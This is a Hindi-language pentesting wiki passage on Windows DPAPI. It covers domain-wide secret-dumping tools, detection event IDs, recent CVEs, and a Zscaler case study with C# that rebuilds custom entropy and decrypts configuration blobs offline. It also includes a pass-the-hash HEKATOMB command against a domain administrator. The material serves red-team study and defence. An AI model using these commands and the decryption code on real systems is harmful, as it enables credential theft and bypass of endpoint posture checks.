SQL Server तक पहुँचने के अन्य तरीकों के लिए, [MSSQL पेनटेस्टिंग](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/) देखें।

## <span class="translation-source-anchor" id="other-tools"></span>अन्य टूल

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) एक ऐसा टूल है जो LDAP डायरेक्टरी से सभी उपयोगकर्ताओं और कंप्यूटरों को निकालने तथा RPC के ज़रिए डोमेन कंट्रोलर बैकअप कुंजी निकालने की प्रक्रिया स्वचालित करता है। इसके बाद स्क्रिप्ट सभी कंप्यूटरों के IP पते ढूँढ़ेगी और सभी उपयोगकर्ताओं के DPAPI ब्लॉब प्राप्त करने तथा डोमेन बैकअप कुंजी से सब कुछ डिक्रिप्ट करने के लिए हर कंप्यूटर पर smbclient चलाएगी।

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

LDAP से निकाली गई कंप्यूटरों की सूची से आप हर सबनेटवर्क का पता लगा सकते हैं, भले ही आपको उनके बारे में पहले से जानकारी न हो !

### DonPAPI 2.x (2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI) DPAPI से सुरक्षित रहस्यों को अपने आप डंप कर सकता है। 2.x रिलीज़ में ये सुविधाएँ जोड़ी गईं:<sup>[[9]](#references)</sup>

* सैकड़ों होस्ट से ब्लॉब का समानांतर संग्रह
* **context 3** मास्टरकीज़ का पार्सिंग और Hashcat क्रैकिंग का स्वचालित एकीकरण
* Chrome के "App-Bound" एन्क्रिप्टेड कुकीज़ के लिए समर्थन (अगला अनुभाग देखें)
* एंडपॉइंट को बार-बार पोल करने और नए बनाए गए ब्लॉब में अंतर देखने के लिए नया **`--snapshot`** मोड 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) मास्टरकी/क्रेडेंशियल/वॉल्ट फ़ाइलों के लिए C# पार्सर है, जो Hashcat/JtR फ़ॉर्मैट में आउटपुट दे सकता है और वैकल्पिक रूप से क्रैकिंग को स्वचालित रूप से शुरू कर सकता है। यह Windows 11 24H1 तक के मशीन और उपयोगकर्ता मास्टरकी फ़ॉर्मैट का पूर्ण समर्थन करता है।<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>आम डिटेक्शन

- `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` और अन्य DPAPI-संबंधित डायरेक्टरी में फ़ाइलों तक पहुँच।
    - विशेष रूप से **C$** या **ADMIN$** जैसे नेटवर्क शेयर से।
- LSASS मेमोरी तक पहुँचने या मास्टरकी डंप करने के लिए **Mimikatz**, **SharpDPAPI** या इसी तरह के टूल का उपयोग।
- इवेंट **4662**: *किसी ऑब्जेक्ट पर ऑपरेशन किया गया* – इसे **`BCKUPKEY`** ऑब्जेक्ट तक पहुँच से सहसंबंधित किया जा सकता है।
- इवेंट **4673/4674** , जब कोई प्रक्रिया *SeTrustedCredManAccessPrivilege* (क्रेडेंशियल मैनेजर) का अनुरोध करती है

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>2023–2025 की कमजोरियाँ और इकोसिस्टम में बदलाव

* **CVE-2023-36004 – Windows DPAPI Secure Channel Spoofing** (नवंबर 2023)। नेटवर्क पहुँच वाला हमलावर किसी डोमेन सदस्य को दुर्भावनापूर्ण DPAPI बैकअप कुंजी प्राप्त करने के लिए बहका सकता था, जिससे उपयोगकर्ता मास्टरकी को डिक्रिप्ट करना संभव हो जाता। नवंबर 2023 के संचयी अपडेट में पैच किया गया – व्यवस्थापकों को सुनिश्चित करना चाहिए कि DC और वर्कस्टेशन पूरी तरह पैच किए गए हों।<sup>[[4]](#references)</sup>
* **Chrome 127 की “App-Bound” कुकी एन्क्रिप्शन** (जुलाई 2024) ने पुराने केवल-DPAPI सुरक्षा तंत्र की जगह एक अतिरिक्त कुंजी का उपयोग किया, जो उपयोगकर्ता के **Credential Manager** में संग्रहित होती है। कुकीज़ को ऑफ़लाइन डिक्रिप्ट करने के लिए अब DPAPI मास्टरकी और **GCM-wrapped app-bound key**—दोनों की आवश्यकता होती है। SharpChrome v2.3 और DonPAPI 2.x, उपयोगकर्ता संदर्भ में चलाए जाने पर, अतिरिक्त कुंजी पुनर्प्राप्त कर सकते हैं।<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>केस स्टडी: Zscaler Client Connector – SID से प्राप्त कस्टम एंट्रॉपी

Zscaler Client Connector कई कॉन्फ़िगरेशन फ़ाइलें `C:\ProgramData\Zscaler` के अंतर्गत संग्रहित करता है (जैसे `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`)।  हर फ़ाइल **DPAPI (Machine scope)** से एन्क्रिप्ट की जाती है, लेकिन विक्रेता **कस्टम एंट्रॉपी** देता है, जिसकी *रनटाइम पर गणना की जाती है* , न कि उसे डिस्क पर संग्रहित किया जाता है।<sup>[[1]](#references)</sup>

एंट्रॉपी दो तत्वों से फिर से बनाई जाती है:

1. `ZSACredentialProvider.dll` के भीतर एम्बेड किया गया हार्ड-कोडेड सीक्रेट।
2. उस Windows खाते का **SID** जिससे कॉन्फ़िगरेशन संबंधित है।

DLL में लागू एल्गोरिदम इसके समतुल्य है:

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

चूँकि रहस्य ऐसी DLL में अंतर्निहित है जिसे डिस्क से पढ़ा जा सकता है, **SYSTEM अधिकारों वाला कोई भी स्थानीय हमलावर किसी भी SID के लिए एन्ट्रॉपी दोबारा बना सकता है** और ब्लॉब को ऑफ़लाइन डिक्रिप्ट कर सकता है:

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

डिक्रिप्शन से पूरा JSON कॉन्फ़िगरेशन प्राप्त होता है, जिसमें हर **डिवाइस की सुरक्षा-स्थिति जाँच** और उसका अपेक्षित मान शामिल है – यह जानकारी क्लाइंट-साइड बायपास का प्रयास करते समय बहुत उपयोगी होती है।

> सुझाव: अन्य एन्क्रिप्टेड आर्टिफ़ैक्ट (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`) DPAPI से **बिना** एन्ट्रॉपी के सुरक्षित हैं (`16` शून्य बाइट)। इसलिए SYSTEM विशेषाधिकार प्राप्त करने के बाद इन्हें सीधे `ProtectedData.Unprotect` से डिक्रिप्ट किया जा सकता है।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Synacktiv – क्या आपको अपने ज़ीरो ट्रस्ट पर भरोसा करना चाहिए? Zscaler की सुरक्षा-स्थिति जाँच को बायपास करना](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [DPAPI रहस्य। DPAPI में सुरक्षा विश्लेषण और डेटा पुनर्प्राप्ति](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Mimikatz और C++ से DPAPI-एन्क्रिप्टेड रहस्यों को पढ़ना](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 - Windows DPAPI (डेटा सुरक्षा अनुप्रयोग प्रोग्रामिंग इंटरफ़ेस) स्पूफ़िंग भेद्यता](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Windows पर Chrome कुकीज़ की सुरक्षा बेहतर बनाना](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: DPAPI की वैकल्पिक एन्ट्रॉपी का सरल निष्कर्षण](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [hashcat v6.2.6 रिलीज़ नोट्स](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop – GitHub रिपॉज़िटरी](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 – PyPI प्रोजेक्ट पेज](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket – dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: AD ACL का दुरुपयोग, KeePassXC Argon2 क्रैकिंग और DC एडमिन तक DPAPI डिक्रिप्शन](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome – उपयोग और विकल्प](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI का वास्तविक दुनिया में इस्तेमाल: संगठनों पर वास्तविक हमलों में AI का उपयोग](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn - एन्क्रिप्टेड रिपोर्ट सर्वर डेटा संग्रहीत करना](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn - RSReportServer.config कॉन्फ़िगरेशन फ़ाइल](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
